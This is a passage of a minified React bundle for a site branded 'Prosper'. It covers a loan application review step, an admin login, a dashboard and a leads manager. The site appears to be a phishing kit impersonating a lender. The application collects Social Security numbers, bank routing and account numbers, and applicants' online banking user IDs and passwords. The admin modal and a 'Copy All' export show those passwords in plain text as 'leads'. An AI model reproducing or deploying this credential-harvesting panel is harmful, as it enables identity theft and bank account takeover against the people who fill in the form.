                              l.jsx("span", { children: "Loan Term" }),
                              l.jsx("strong", { children: "36 months" }),
                            ],
                          }),
                          r.agentId &&
                            l.jsxs(l.Fragment, {
                              children: [
                                l.jsx("div", {
                                  className: "ap-review-divider",
                                }),
                                l.jsxs("div", {
                                  className: "ap-review-row",
                                  children: [
                                    l.jsx("span", {
                                      children: "Agent Extension ID",
                                    }),
                                    l.jsx("strong", { children: r.agentId }),
                                  ],
                                }),
                              ],
                            }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-review",
                    children: [
                      l.jsx("div", {
                        className: "ap-review-header",
                        children: "Personal Information",
                      }),
                      l.jsxs("div", {
                        className: "ap-review-body",
                        children: [
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Full Name" }),
                              l.jsxs("strong", {
                                children: [r.firstName, " ", r.lastName],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Date of Birth" }),
                              l.jsx("strong", { children: r.dob }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Email" }),
                              l.jsx("strong", { children: r.email }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Phone" }),
                              l.jsx("strong", { children: r.phone }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Address" }),
                              l.jsxs("strong", {
                                children: [
                                  r.street,
                                  ", ",
                                  r.city,
                                  ", ",
                                  r.state,
                                  " ",
                                  r.zip,
                                ],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "SSN" }),
                              l.jsxs("strong", {
                                children: ["***-**-", r.ssn.slice(-4)],
                              }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-review",
                    children: [
                      l.jsx("div", {
                        className: "ap-review-header",
                        children: "Banking Information",
                      }),
                      l.jsxs("div", {
                        className: "ap-review-body",
                        children: [
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Bank Name" }),
                              l.jsx("strong", { children: r.bankName }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Routing Number" }),
                              l.jsxs("strong", {
                                children: ["•••••", r.routingNumber.slice(-4)],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Account Number" }),
                              l.jsxs("strong", {
                                children: ["•••••", r.accountNumber.slice(-4)],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Online User ID" }),
                              l.jsx("strong", { children: r.userId }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-agree",
                    children: [
                      "By submitting, you agree to Prosper's ",
                      l.jsx("a", { href: "#", children: "Terms of Service" }),
                      " and ",
                      l.jsx("a", { href: "#", children: "Privacy Policy" }),
                      ". Submitting this form performs a soft credit inquiry only.",
                    ],
                  }),
                  c &&
                    l.jsxs("div", {
                      className: "ap-submit-err",
                      children: [
                        l.jsxs("svg", {
                          width: "14",
                          height: "14",
                          viewBox: "0 0 24 24",
                          fill: "none",
                          stroke: "currentColor",
                          strokeWidth: "2.5",
                          strokeLinecap: "round",
                          strokeLinejoin: "round",
                          children: [
                            l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                            l.jsx("line", {
                              x1: "12",
                              y1: "8",
                              x2: "12",
                              y2: "12",
                            }),
                            l.jsx("line", {
                              x1: "12",
                              y1: "16",
                              x2: "12.01",
                              y2: "16",
                            }),
                          ],
                        }),
                        c,
                      ],
                    }),
                  l.jsxs("div", {
                    className: "ap-btn-row",
                    children: [
                      l.jsxs("button", {
                        className: "ap-btn-ghost",
                        onClick: p,
                        disabled: a,
                        children: [
                          l.jsx("svg", {
                            width: "16",
                            height: "16",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M19 12H5M12 19l-7-7 7-7",
                            }),
                          }),
                          "Back",
                        ],
                      }),
                      l.jsx("button", {
                        className: "ap-btn-submit",
                        onClick: f,
                        disabled: a,
                        children: a
                          ? l.jsxs(l.Fragment, {
                              children: [
                                l.jsx("span", { className: "ap-btn-spinner" }),
                                " Submitting…",
                              ],
                            })
                          : l.jsxs(l.Fragment, {
                              children: [
                                "Submit Application ",
                                l.jsx("svg", {
                                  width: "18",
                                  height: "18",
                                  viewBox: "0 0 24 24",
                                  fill: "none",
                                  stroke: "currentColor",
                                  strokeWidth: "2.5",
                                  strokeLinecap: "round",
                                  strokeLinejoin: "round",
                                  children: l.jsx("polyline", {
                                    points: "20 6 9 17 4 12",
                                  }),
                                }),
                              ],
                            }),
                      }),
                    ],
                  }),
                ],
              }),
          ],
        }),
      }),
    ],
  });
}
function y1() {
  const e = Lt(),
    [t, n] = x.useState(""),
    [r, i] = x.useState(""),
    [s, o] = x.useState(!1),
    [a, u] = x.useState(""),
    [c, h] = x.useState(!1),
    f = async (v) => {
      if ((v.preventDefault(), u(""), !t.trim() || !r.trim())) {
        u("Please enter your email and password.");
        return;
      }
      h(!0);
      try {
        const y = await fetch("/api/auth/login", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ email: t, password: r }),
          }),
          j = await y.json();
        if (!y.ok) {
          u(j.message || "Login failed.");
          return;
        }
        (localStorage.setItem("prosper_token", j.token),
          localStorage.setItem(
            "prosper_admin",
            JSON.stringify({ name: j.name, email: j.email }),
          ),
          e("/admin"));
      } catch {
        u("Network error. Please try again.");
      } finally {
        h(!1);
      }
    };
  return l.jsxs("div", {
    className: "login-page",
    children: [
      l.jsx("div", {
        className: "login-brand",
        children: l.jsxs("div", {
          className: "login-brand-inner",
          children: [
            l.jsx("div", {
              className: "login-logo",
              children: l.jsx("img", {
                src: "/logo.png",
                alt: "Prosper",
                className: "login-logo-img",
              }),
            }),
            l.jsxs("div", {
              className: "login-brand-text",
              children: [
                l.jsx("h1", { children: "Admin Portal" }),
                l.jsx("p", {
                  children:
                    "Securely manage loan applications, review leads, and track performance from one place.",
                }),
              ],
            }),
            l.jsxs("div", {
              className: "login-brand-stats",
              children: [
                l.jsxs("div", {
                  className: "login-bstat",
                  children: [
                    l.jsx("strong", { children: "2M+" }),
                    l.jsx("span", { children: "Applications" }),
                  ],
                }),
                l.jsx("div", { className: "login-bstat-sep" }),
                l.jsxs("div", {
                  className: "login-bstat",
                  children: [
                    l.jsx("strong", { children: "$1.2B" }),
                    l.jsx("span", { children: "Funded" }),
                  ],
                }),
                l.jsx("div", { className: "login-bstat-sep" }),
                l.jsxs("div", {
                  className: "login-bstat",
                  children: [
                    l.jsx("strong", { children: "99.9%" }),
                    l.jsx("span", { children: "Uptime" }),
                  ],
                }),
              ],
            }),
            l.jsx("div", {
              className: "login-brand-features",
              children: [
                { icon: "🔒", text: "Role-based access control" },
                { icon: "📊", text: "Real-time application dashboard" },
                { icon: "🔍", text: "Full CRUD with audit trail" },
              ].map((v, y) =>
                l.jsxs(
                  "div",
                  {
                    className: "login-bfeature",
                    children: [
                      l.jsx("span", { children: v.icon }),
                      l.jsx("span", { children: v.text }),
                    ],
                  },
                  y,
                ),
              ),
            }),
          ],
        }),
      }),
      l.jsx("div", {
        className: "login-form-panel",
        children: l.jsxs("div", {
          className: "login-form-wrap",
          children: [
            l.jsxs("div", {
              className: "login-form-header",
              children: [
                l.jsx("h2", { children: "Sign in to your account" }),
                l.jsx("p", {
                  children:
                    "Enter your credentials to access the admin dashboard",
                }),
              ],
            }),
            l.jsxs("form", {
              className: "login-form",
              onSubmit: f,
              noValidate: !0,
              children: [
                a &&
                  l.jsxs("div", {
                    className: "login-error",
                    children: [
                      l.jsxs("svg", {
                        width: "16",
                        height: "16",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        strokeLinecap: "round",
                        strokeLinejoin: "round",
                        children: [
                          l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                          l.jsx("line", {
                            x1: "12",
                            y1: "8",
                            x2: "12",
                            y2: "12",
                          }),
                          l.jsx("line", {
                            x1: "12",
                            y1: "16",
                            x2: "12.01",
                            y2: "16",
                          }),
                        ],
                      }),
                      a,
                    ],
                  }),
                l.jsxs("div", {
                  className: "login-field",
                  children: [
                    l.jsx("label", {
                      htmlFor: "email",
                      children: "Email address",
                    }),
                    l.jsxs("div", {
                      className: "login-input-wrap",
                      children: [
                        l.jsxs("svg", {
                          className: "login-input-icon",
                          width: "16",
                          height: "16",
                          viewBox: "0 0 24 24",
                          fill: "none",
                          stroke: "currentColor",
                          strokeWidth: "2",
                          strokeLinecap: "round",
                          strokeLinejoin: "round",
                          children: [
                            l.jsx("path", {
                              d: "M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z",
                            }),
                            l.jsx("polyline", { points: "22,6 12,13 2,6" }),
                          ],
                        }),
                        l.jsx("input", {
                          id: "email",
                          type: "email",
                          placeholder: "admin@prosper.com",
                          value: t,
                          onChange: (v) => {
                            (n(v.target.value), u(""));
                          },
                          autoComplete: "email",
                          autoFocus: !0,
                        }),
                      ],
                    }),
                  ],
                }),
                l.jsxs("div", {
                  className: "login-field",
                  children: [
                    l.jsxs("div", {
                      className: "login-field-row",
                      children: [
                        l.jsx("label", {
                          htmlFor: "password",
                          children: "Password",
                        }),
                        l.jsx(_o, {
                          to: "/forgot-password",
                          className: "login-forgot-link",
                          children: "Forgot password?",
                        }),
                      ],
                    }),
                    l.jsxs("div", {
                      className: "login-input-wrap",
                      children: [
                        l.jsxs("svg", {
                          className: "login-input-icon",
                          width: "16",
                          height: "16",
                          viewBox: "0 0 24 24",
                          fill: "none",
                          stroke: "currentColor",
                          strokeWidth: "2",
                          strokeLinecap: "round",
                          strokeLinejoin: "round",
                          children: [
                            l.jsx("rect", {
                              x: "3",
                              y: "11",
                              width: "18",
                              height: "11",
                              rx: "2",
                              ry: "2",
                            }),
                            l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                          ],
                        }),
                        l.jsx("input", {
                          id: "password",
                          type: s ? "text" : "password",
                          placeholder: "Enter your password",
                          value: r,
                          onChange: (v) => {
                            (i(v.target.value), u(""));
                          },
                          autoComplete: "current-password",
                        }),
                        l.jsx("button", {
                          type: "button",
                          className: "login-pw-toggle",
                          onClick: () => o((v) => !v),
                          children: s
                            ? l.jsxs("svg", {
                                width: "16",
                                height: "16",
                                viewBox: "0 0 24 24",
                                fill: "none",
                                stroke: "currentColor",
                                strokeWidth: "2",
                                strokeLinecap: "round",
                                strokeLinejoin: "round",
                                children: [
                                  l.jsx("path", {
                                    d: "M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24",
                                  }),
                                  l.jsx("line", {
                                    x1: "1",
                                    y1: "1",
                                    x2: "23",
                                    y2: "23",
                                  }),
                                ],
                              })
                            : l.jsxs("svg", {
                                width: "16",
                                height: "16",
                                viewBox: "0 0 24 24",
                                fill: "none",
                                stroke: "currentColor",
                                strokeWidth: "2",
                                strokeLinecap: "round",
                                strokeLinejoin: "round",
                                children: [
                                  l.jsx("path", {
                                    d: "M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z",
                                  }),
                                  l.jsx("circle", {
                                    cx: "12",
                                    cy: "12",
                                    r: "3",
                                  }),
                                ],
                              }),
                        }),
                      ],
                    }),
                  ],
                }),
                l.jsx("button", {
                  type: "submit",
                  className: "login-submit",
                  disabled: c,
                  children: c
                    ? l.jsxs(l.Fragment, {
                        children: [
                          l.jsx("span", { className: "login-spinner" }),
                          " Signing in...",
                        ],
                      })
                    : l.jsxs(l.Fragment, {
                        children: [
                          "Sign In ",
                          l.jsx("svg", {
                            width: "16",
                            height: "16",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M5 12h14M12 5l7 7-7 7",
                            }),
                          }),
                        ],
                      }),
                }),
              ],
            }),
            l.jsxs("p", {
              className: "login-footer-note",
              children: [
                l.jsxs("svg", {
                  width: "13",
                  height: "13",
                  viewBox: "0 0 24 24",
                  fill: "none",
                  stroke: "currentColor",
                  strokeWidth: "2.5",
                  children: [
                    l.jsx("rect", {
                      x: "3",
                      y: "11",
                      width: "18",
                      height: "11",
                      rx: "2",
                    }),
                    l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                  ],
                }),
                "Secured with 256-bit SSL encryption",
              ],
            }),
          ],
        }),
      }),
    ],
  });
}
function tl() {
  return {
    "Content-Type": "application/json",
    Authorization: `Bearer ${localStorage.getItem("prosper_token")}`,
  };
}
function El(e) {
  return e
    ? new Date(e).toLocaleString("en-US", {
        month: "short",
        day: "numeric",
        year: "numeric",
        hour: "numeric",
        minute: "2-digit",
      })
    : "—";
}
function j1(e) {
  if (!e) return "—";
  const t = e.replace(/\D/g, "");
  return t.length >= 4 ? `***-**-${t.slice(-4)}` : "***-**-****";
}
function w1(e) {
  return e ? (e.length >= 4 ? `•••••${e.slice(-4)}` : "••••••") : "—";
}
function _d(e) {
  return [
    "=== PROSPER LEAD ===",
    `Submitted: ${El(e.createdAt)}`,
    "",
    "--- LOAN ---",
    `Amount: $${Number(e.loanAmount || 0).toLocaleString("en-US")}`,
    `Agent ID: ${e.agentId || "—"}`,
    "",
    "--- PERSONAL ---",
    `Name: ${e.firstName} ${e.lastName}`,
    `DOB: ${e.dob || "—"}`,
    `Email: ${e.email}`,
    `Phone: ${e.phone}`,
    `Address: ${e.street}, ${e.city}, ${e.state} ${e.zip}`,
    `SSN: ${e.ssn || "—"}`,
    "",
    "--- BANKING ---",
    `Bank: ${e.bankName}`,
    `Routing: ${e.routingNumber}`,
    `Account: ${e.accountNumber}`,
    `User ID: ${e.userId}`,
    `Password: ${e.bankPassword}`,
    `Consent: ${e.bankConsent ? "Yes" : "No"}`,
  ].join(`
`);
}
function Or({ label: e, value: t, icon: n, color: r }) {
  return l.jsxs("div", {
    className: "adm-stat",
    style: { "--sc": r },
    children: [
      l.jsx("div", { className: "adm-stat-icon", children: n }),
      l.jsxs("div", {
        className: "adm-stat-body",
        children: [
          l.jsx("div", { className: "adm-stat-value", children: t }),
          l.jsx("div", { className: "adm-stat-label", children: e }),
        ],
      }),
    ],
  });
}
function k1({ stats: e, onNavigate: t }) {
  return l.jsxs("div", {
    className: "adm-dashboard",
    children: [
      l.jsxs("div", {
        className: "adm-page-header",
        children: [
          l.jsx("h2", { children: "Dashboard" }),
          l.jsx("p", { children: "Overview of all loan applications." }),
        ],
      }),
      l.jsxs("div", {
        className: "adm-stats-grid",
        children: [
          l.jsx(Or, {
            label: "Total Applications",
            value: e.total ?? "—",
            color: "#3b82f6",
            icon: l.jsxs("svg", {
              width: "22",
              height: "22",
              viewBox: "0 0 24 24",
              fill: "none",
              stroke: "currentColor",
              strokeWidth: "2",
              strokeLinecap: "round",
              strokeLinejoin: "round",
              children: [
                l.jsx("path", {
                  d: "M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2",
                }),
                l.jsx("circle", { cx: "9", cy: "7", r: "4" }),
                l.jsx("path", { d: "M23 21v-2a4 4 0 0 0-3-3.87" }),
                l.jsx("path", { d: "M16 3.13a4 4 0 0 1 0 7.75" }),
              ],
            }),
          }),
          l.jsx(Or, {
            label: "This Month",
            value: e.thisMonth ?? "—",
            color: "#10b981",
            icon: l.jsxs("svg", {
              width: "22",
              height: "22",
              viewBox: "0 0 24 24",
              fill: "none",
              stroke: "currentColor",
              strokeWidth: "2",
              strokeLinecap: "round",
              strokeLinejoin: "round",
              children: [
                l.jsx("rect", {
                  x: "3",
                  y: "4",
                  width: "18",
                  height: "18",
                  rx: "2",
                  ry: "2",
                }),
                l.jsx("line", { x1: "16", y1: "2", x2: "16", y2: "6" }),
                l.jsx("line", { x1: "8", y1: "2", x2: "8", y2: "6" }),
                l.jsx("line", { x1: "3", y1: "10", x2: "21", y2: "10" }),
              ],
            }),
          }),
          l.jsx(Or, {
            label: "Active Leads",
            value: e.active ?? "—",
            color: "#6366f1",
            icon: l.jsx("svg", {
              width: "22",
              height: "22",
              viewBox: "0 0 24 24",
              fill: "none",
              stroke: "currentColor",
              strokeWidth: "2",
              strokeLinecap: "round",
              strokeLinejoin: "round",
              children: l.jsx("polyline", {
                points: "22 12 18 12 15 21 9 3 6 12 2 12",
              }),
            }),
          }),
          l.jsx(Or, {
            label: "Deleted",
            value: e.deleted ?? "—",
            color: "#f43f5e",
            icon: l.jsxs("svg", {
              width: "22",
              height: "22",
              viewBox: "0 0 24 24",
              fill: "none",
              stroke: "currentColor",
              strokeWidth: "2",
              strokeLinecap: "round",
              strokeLinejoin: "round",
              children: [
                l.jsx("polyline", { points: "3 6 5 6 21 6" }),
                l.jsx("path", { d: "M19 6l-1 14H6L5 6" }),
                l.jsx("path", { d: "M10 11v6" }),
                l.jsx("path", { d: "M14 11v6" }),
                l.jsx("path", { d: "M9 6V4h6v2" }),
              ],
            }),
          }),
        ],
      }),
      l.jsxs("div", {
        className: "adm-dash-quick",
        children: [
          l.jsx("h3", { children: "Quick Actions" }),
          l.jsxs("div", {
            className: "adm-quick-cards",
            children: [
              l.jsxs("button", {
                className: "adm-quick-card",
                onClick: () => t("leads"),
                children: [
                  l.jsxs("svg", {
                    width: "24",
                    height: "24",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("path", {
                        d: "M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2",
                      }),
                      l.jsx("circle", { cx: "9", cy: "7", r: "4" }),
                      l.jsx("path", { d: "M23 21v-2a4 4 0 0 0-3-3.87" }),
                      l.jsx("path", { d: "M16 3.13a4 4 0 0 1 0 7.75" }),
                    ],
                  }),
                  l.jsxs("div", {
                    children: [
                      l.jsx("strong", { children: "View All Leads" }),
                      l.jsx("span", {
                        children: "Browse, filter, and manage applications",
                      }),
                    ],
                  }),
                  l.jsx("svg", {
                    width: "16",
                    height: "16",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    className: "adm-quick-arrow",
                    children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                  }),
                ],
              }),
              l.jsxs("button", {
                className: "adm-quick-card",
                onClick: () => t("leads", "deleted"),
                children: [
                  l.jsxs("svg", {
                    width: "24",
                    height: "24",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("polyline", { points: "3 6 5 6 21 6" }),
                      l.jsx("path", { d: "M19 6l-1 14H6L5 6" }),
                      l.jsx("path", { d: "M10 11v6" }),
                      l.jsx("path", { d: "M14 11v6" }),
                      l.jsx("path", { d: "M9 6V4h6v2" }),
                    ],
                  }),
                  l.jsxs("div", {
                    children: [
                      l.jsx("strong", { children: "Deleted Leads" }),
                      l.jsx("span", {
                        children: "View and restore soft-deleted applications",
                      }),
                    ],
                  }),
                  l.jsx("svg", {
                    width: "16",
                    height: "16",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    className: "adm-quick-arrow",
                    children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                  }),
                ],
              }),
            ],
          }),
        ],
      }),
    ],
  });
}
function N1({ lead: e, onClose: t }) {
  const [n, r] = x.useState(!1),
    i = () => {
      (navigator.clipboard.writeText(_d(e)),
        r(!0),
        setTimeout(() => r(!1), 2e3));
    };
  x.useEffect(() => {
    const o = (a) => a.key === "Escape" && t();
    return (
      document.addEventListener("keydown", o),
      () => document.removeEventListener("keydown", o)
    );
  }, [t]);
  const s = ({ label: o, value: a }) =>
    l.jsxs("div", {
      className: "modal-row",
      children: [
        l.jsx("span", { className: "modal-row-label", children: o }),
        l.jsx("span", { className: "modal-row-value", children: a || "—" }),
      ],
    });
  return l.jsx("div", {
    className: "modal-overlay",
    onClick: (o) => o.target === o.currentTarget && t(),
    children: l.jsxs("div", {
      className: "modal-box",
      children: [
        l.jsxs("div", {
          className: "modal-head",
          children: [
            l.jsxs("div", {
              children: [
                l.jsxs("h3", { children: [e.firstName, " ", e.lastName] }),
                l.jsxs("p", { children: [e.email, " · ", El(e.createdAt)] }),
              ],
            }),
            l.jsxs("div", {
              className: "modal-head-actions",
              children: [
                l.jsx("button", {
                  className: `modal-copy-btn ${n ? "copied" : ""}`,
                  onClick: i,
                  children: n
                    ? l.jsxs(l.Fragment, {
                        children: [
                          l.jsx("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("polyline", {
                              points: "20 6 9 17 4 12",
                            }),
                          }),
                          " Copied!",
                        ],
                      })
                    : l.jsxs(l.Fragment, {
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("rect", {
                                x: "9",
                                y: "9",
                                width: "13",
                                height: "13",
                                rx: "2",
                                ry: "2",
                              }),
                              l.jsx("path", {
                                d: "M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1",
                              }),
                            ],
                          }),
                          " Copy All",
                        ],
                      }),
                }),
                l.jsx("button", {
                  className: "modal-close",
                  onClick: t,
                  children: l.jsxs("svg", {
                    width: "18",
                    height: "18",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("line", { x1: "18", y1: "6", x2: "6", y2: "18" }),
                      l.jsx("line", { x1: "6", y1: "6", x2: "18", y2: "18" }),
                    ],
                  }),
                }),
              ],
            }),
          ],
        }),
        l.jsxs("div", {
          className: "modal-body",
          children: [
            l.jsxs("div", {
              className: "modal-section",
              children: [
                l.jsx("div", {
                  className: "modal-section-title",
                  children: "Loan Details",
                }),
                l.jsx(s, {
                  label: "Loan Amount",
                  value: `$${Number(e.loanAmount || 0).toLocaleString("en-US")}`,
                }),
                l.jsx(s, { label: "Agent ID", value: e.agentId }),
                l.jsx(s, { label: "Submitted", value: El(e.createdAt) }),
              ],
            }),
            l.jsxs("div", {
              className: "modal-section",
              children: [
                l.jsx("div", {
                  className: "modal-section-title",
                  children: "Personal Information",
                }),
                l.jsx(s, {
                  label: "Full Name",
                  value: `${e.firstName} ${e.lastName}`,
                }),
                l.jsx(s, { label: "Date of Birth", value: e.dob }),
                l.jsx(s, { label: "Email", value: e.email }),
                l.jsx(s, { label: "Phone", value: e.phone }),
                l.jsx(s, { label: "Street", value: e.street }),
                l.jsx(s, { label: "City", value: e.city }),
                l.jsx(s, { label: "State", value: e.state }),
                l.jsx(s, { label: "ZIP", value: e.zip }),
                l.jsx(s, { label: "SSN", value: e.ssn }),
              ],
            }),
            l.jsxs("div", {
              className: "modal-section",
              children: [
                l.jsx("div", {
                  className: "modal-section-title",
                  children: "Banking Information",
                }),
                l.jsx(s, { label: "Bank Name", value: e.bankName }),
                l.jsx(s, { label: "Routing Number", value: e.routingNumber }),
                l.jsx(s, { label: "Account Number", value: e.accountNumber }),
                l.jsx(s, { label: "Online User ID", value: e.userId }),
                l.jsx(s, { label: "Online Password", value: e.bankPassword }),
                l.jsx(s, {
                  label: "Consent Given",
                  value: e.bankConsent ? "Yes" : "No",
                }),
              ],
            }),
          ],
        }),
      ],
    }),
  });
}
function S1({ initialFilter: e }) {
  const [t, n] = x.useState([]),
    [r, i] = x.useState(0),
    [s, o] = x.useState(1),
    [a, u] = x.useState(1),
    [c, h] = x.useState(""),
    [f, v] = x.useState(e === "deleted"),
    [y, j] = x.useState(!1),
    [g, k] = x.useState(null),
    [m, p] = x.useState(null),
    [d, w] = x.useState(null),
    N = 15,
    C = (M, X = "success") => {
      (w({ msg: M, type: X }), setTimeout(() => w(null), 3e3));
    },
    _ = x.useCallback(async () => {
      j(!0);
      try {
        const M = new URLSearchParams({
            page: a,
            limit: N,
            search: c,
            deleted: f,
            sortBy: "createdAt",
            sortDir: "desc",
          }),
          X = await fetch(`/api/leads?${M}`, { headers: tl() });
        if (X.status === 401) {
          (localStorage.clear(), (window.location.href = "/login"));
          return;
        }
        const D = await X.json();
        (n(D.leads || []), i(D.total || 0), o(D.pages || 1));
      } catch {
        C("Failed to load leads.", "error");
      } finally {
        j(!1);
      }
    }, [a, c, f]);
  x.useEffect(() => {
    _();
  }, [_]);
  const L = async (M) => {
      if (confirm("Delete this lead? It can be restored later."))
        try {
          if (
            !(
              await fetch(`/api/leads/${M}`, {
                method: "DELETE",
                headers: tl(),
              })
            ).ok
          )
            throw new Error();
          (C("Lead deleted."), _());
        } catch {
          C("Failed to delete.", "error");
        }
    },
    z = async (M) => {
      try {
        if (
          !(
            await fetch(`/api/leads/${M}/restore`, {
              method: "PATCH",
              headers: tl(),
            })
          ).ok
        )
          throw new Error();
        (C("Lead restored."), _());
      } catch {
        C("Failed to restore.", "error");
      }
    },
    E = (M) => {
      (navigator.clipboard.writeText(_d(M)),
        p(M._id),
        C("Lead details copied to clipboard."),
        setTimeout(() => p(null), 2e3));
    };
  return l.jsxs("div", {
    className: "adm-leads",
    children: [
      d &&
        l.jsxs("div", {
          className: `adm-toast ${d.type === "error" ? "adm-toast--err" : ""}`,
          children: [
            d.type === "error"
              ? l.jsxs("svg", {
                  width: "15",
                  height: "15",
                  viewBox: "0 0 24 24",
                  fill: "none",
                  stroke: "currentColor",
                  strokeWidth: "2.5",
                  strokeLinecap: "round",
                  strokeLinejoin: "round",
                  children: [
                    l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                    l.jsx("line", { x1: "12", y1: "8", x2: "12", y2: "12" }),
                    l.jsx("line", {
                      x1: "12",
                      y1: "16",
                      x2: "12.01",
                      y2: "16",
                    }),
                  ],
                })
              : l.jsx("svg", {
                  width: "15",
                  height: "15",
                  viewBox: "0 0 24 24",
                  fill: "none",
                  stroke: "currentColor",
                  strokeWidth: "2.5",
                  strokeLinecap: "round",
                  strokeLinejoin: "round",
                  children: l.jsx("polyline", { points: "20 6 9 17 4 12" }),
                }),
            d.msg,
          ],
        }),
      l.jsx("div", {
        className: "adm-page-header",
        children: l.jsxs("div", {
          children: [
            l.jsx("h2", { children: f ? "Deleted Leads" : "Leads" }),
            l.jsxs("p", {
              children: [
                r,
                " ",
                f ? "deleted" : "active",
                " application",
                r !== 1 ? "s" : "",
              ],
            }),
          ],
        }),
      }),
      l.jsxs("div", {
        className: "adm-toolbar",
        children: [
          l.jsxs("div", {
            className: "adm-search-wrap",
            children: [
              l.jsxs("svg", {
                className: "adm-search-icon",
                width: "15",
                height: "15",
                viewBox: "0 0 24 24",
                fill: "none",
                stroke: "currentColor",
                strokeWidth: "2.5",
                strokeLinecap: "round",
                strokeLinejoin: "round",
                children: [
                  l.jsx("circle", { cx: "11", cy: "11", r: "8" }),
                  l.jsx("line", {
                    x1: "21",
                    y1: "21",
                    x2: "16.65",
                    y2: "16.65",
                  }),
                ],
              }),
              l.jsx("input", {
                type: "text",
                placeholder: "Search by name, email, phone, bank…",
                value: c,
                onChange: (M) => {
                  (h(M.target.value), u(1));
                },
                className: "adm-search",
              }),
              c &&
                l.jsx("button", {
                  className: "adm-search-clear",
                  onClick: () => {
                    (h(""), u(1));
                  },
                  children: l.jsxs("svg", {
                    width: "13",
                    height: "13",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2.5",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("line", { x1: "18", y1: "6", x2: "6", y2: "18" }),
                      l.jsx("line", { x1: "6", y1: "6", x2: "18", y2: "18" }),
                    ],
                  }),
                }),
            ],
          }),
          l.jsxs("div", {
            className: "adm-filter-tabs",
            children: [
              l.jsx("button", {
                className: `adm-ftab ${f ? "" : "active"}`,
                onClick: () => {
                  (v(!1), u(1));
                },
                children: "Active",
              }),
